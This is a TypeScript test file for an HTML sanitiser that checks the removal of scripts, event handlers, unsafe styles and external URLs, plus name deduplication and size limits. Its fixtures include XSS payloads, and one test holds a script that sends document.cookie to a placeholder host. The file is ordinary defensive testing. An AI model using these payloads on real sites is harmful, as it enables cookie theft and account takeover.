import { describe, expect, test } from 'vitest';
import { parseStyle, sanitise } from './sanitise.ts';

const page = (inner: string) => `<div data-name="Page" style="padding:64px">${inner}</div>`;

describe('sanitise', () => {
  test.each([
    ['<script>alert(1)</script>', 'script'],
    ['<img src=x onerror=alert(1)>', 'img'],
    ['<iframe src=//x></iframe>', 'iframe'],
    ['<style>p{}</style>', 'style'],
    ['<svg><foreignObject>x</foreignObject></svg>', 'foreignObject'],
  ])('removes %s and lists it', (bad, tag) => {
    const r = sanitise(page(`<p data-name="Text">Hi</p>${bad}`));
    expect(r.html).not.toMatch(new RegExp(`<${tag}|alert|onerror|p\\{\\}`, 'i'));
    expect(r.html).toContain('Hi</p>');
    expect(r.lost).toContainEqual(expect.objectContaining({ kind: 'tag', what: `<${tag}>` }));
    expect(r.overLimit).toBe(false);
  });

  test('<a href> is unwrapped keeping its text', () => {
    const r = sanitise(page('<p data-name="Link line">Read <a href="javascript:alert(1)">the report</a> now</p>'));
    expect(r.html).toContain('<p data-name="Link line">Read the report now</p>');
    expect(r.lost).toEqual([{ kind: 'tag', what: '<a>', where: 'Page > Link line', reason: 'tag not allowed; its content was kept' }]);
  });

  test('class, id outside defs and onclick removed; id inside defs kept', () => {
    const r = sanitise(page('<div class="x" id="main" onclick="go()" data-name="Box"><svg viewBox="0 0 10 10"><defs><linearGradient id="g1"><stop offset="0" stop-color="#FFFFFF"/></linearGradient></defs><rect id="r1" width="10" height="10" fill="url(#g1)"/></svg></div>'));
    expect(r.html).not.toMatch(/class=|id="main"|onclick|id="r1"/);
    expect(r.html).toContain('<linearGradient id="g1">');
    expect(r.html).toContain('viewBox="0 0 10 10"');
    expect(r.lost.filter((l) => l.kind === 'attr').map((l) => l.what).sort()).toEqual(['class', 'id', 'id', 'onclick']);
    expect(r.lost.find((l) => l.what === 'onclick')!.where).toBe('Page > Box');
  });

  test('style position:fixed, width:50vw and background:url(x) removed; color:var(--accent) kept', () => {
    const r = sanitise(page('<p data-name="T" style="position:fixed; width:50vw; background:url(x); color:var(--accent); filter:blur(2px)">x</p>'));
    expect(r.html).toContain('<p data-name="T" style="color:var(--accent)">');
    expect(r.lost.filter((l) => l.kind === 'value').map((l) => l.what)).toEqual(['position:fixed', 'width:50vw', 'background:url(x)']);
    expect(r.lost.filter((l) => l.kind === 'style').map((l) => l.what)).toEqual(['filter:blur(2px)']);
  });

  test('fill="url(#g1)" kept; fill="url(http://x)" removed', () => {
    const r = sanitise(page('<svg><rect fill="url(#g1)" width="4" height="4"/><circle fill="url(http://x)" stroke="javascript:x" r="2"/></svg>'));
    expect(r.html).toContain('fill="url(#g1)"');
    expect(r.html).not.toContain('http://x');
    expect(r.html).not.toContain('javascript');
    expect(r.lost.filter((l) => l.kind === 'value').map((l) => l.what)).toEqual(['fill="url(http://x)"', 'stroke="javascript:x"']);
  });

  test('duplicate data-name gets " 2"; 45-char name truncated to 40', () => {
    const long = 'A'.repeat(45);
    const r = sanitise(page(`<p data-name="Step">a</p><p data-name="Step">b</p><p data-name="Step">c</p><p data-name="${long}">d</p><p data-name="${'B'.repeat(40)}">e</p><p data-name="${'B'.repeat(40)}">f</p>`));
    expect(r.html).toContain('data-name="Step">a');
    expect(r.html).toContain('data-name="Step 2">b');
    expect(r.html).toContain('data-name="Step 3">c');
    expect(r.html).toContain(`data-name="${'A'.repeat(40)}">d`);
    expect(r.html).toContain(`data-name="${'B'.repeat(38)} 2">f`);
    expect(r.lost.filter((l) => l.kind === 'value')).toHaveLength(4);
  });

  test('401 elements -> overLimit with a limit item', () => {
    const r = sanitise(page('<span data-name="x">.</span>'.repeat(1).concat('<span>.</span>'.repeat(399))));
    expect(r.overLimit).toBe(true);
    expect(r.lost).toContainEqual(expect.objectContaining({ kind: 'limit', what: '401 elements' }));
    expect(sanitise(page('<span>.</span>'.repeat(399))).overLimit).toBe(false);
    const big = sanitise(page(`<p>${'x'.repeat(62_000)}</p>`));
    expect(big.overLimit).toBe(true);
    expect(big.lost).toContainEqual(expect.objectContaining({ kind: 'limit', reason: expect.stringContaining('60 KB') }));
  });

  test('idempotent', () => {
    const messy = page(`<h1 data-name="${'N'.repeat(50)}" class="c" style="color:#FFF; font-size:96px">Big <a>link</a></h1><h1 data-name="${'N'.repeat(50)}">2</h1><svg viewBox="0 0 4 4"><defs><clipPath id="c"><rect width="4" height="4"/></clipPath></defs><g clip-path="url(#c)" onload="x"><path d="M0 0L4 4" stroke="var(--ink)"/></g></svg><script>x</script><!-- hi -->`);
    const once = sanitise(messy);
    expect(once.lost.length).toBeGreaterThan(0);
    const twice = sanitise(once.html);
    expect(twice.lost).toEqual([]);
    expect(twice.html).toBe(once.html);
  });

  test('S15: notes-style HTML with a script: script removed and listed', () => {
    const notes = '<p>Q3 notes: support tickets down 38%.</p><script>fetch("//evil.example/?c="+document.cookie)</script><ul><li>One inbox</li></ul>';
    const r = sanitise(notes);
    expect(r.html).toBe('<p>Q3 notes: support tickets down 38%.</p><ul><li>One inbox</li></ul>');
    expect(r.lost).toEqual([{ kind: 'tag', what: '<script>', where: 'script', reason: 'forbidden tag removed with its content' }]);
  });
});

test('parseStyle respects parentheses and quotes', () => {
  expect(parseStyle("color: var(--ink); background: linear-gradient(90deg, #000000 0%, #FFFFFF 100%); font-family: 'A;B', sans-serif; ;bad")).toEqual([
    ['color', 'var(--ink)'],
    ['background', 'linear-gradient(90deg, #000000 0%, #FFFFFF 100%)'],
    ['font-family', "'A;B', sans-serif"],
  ]);
});
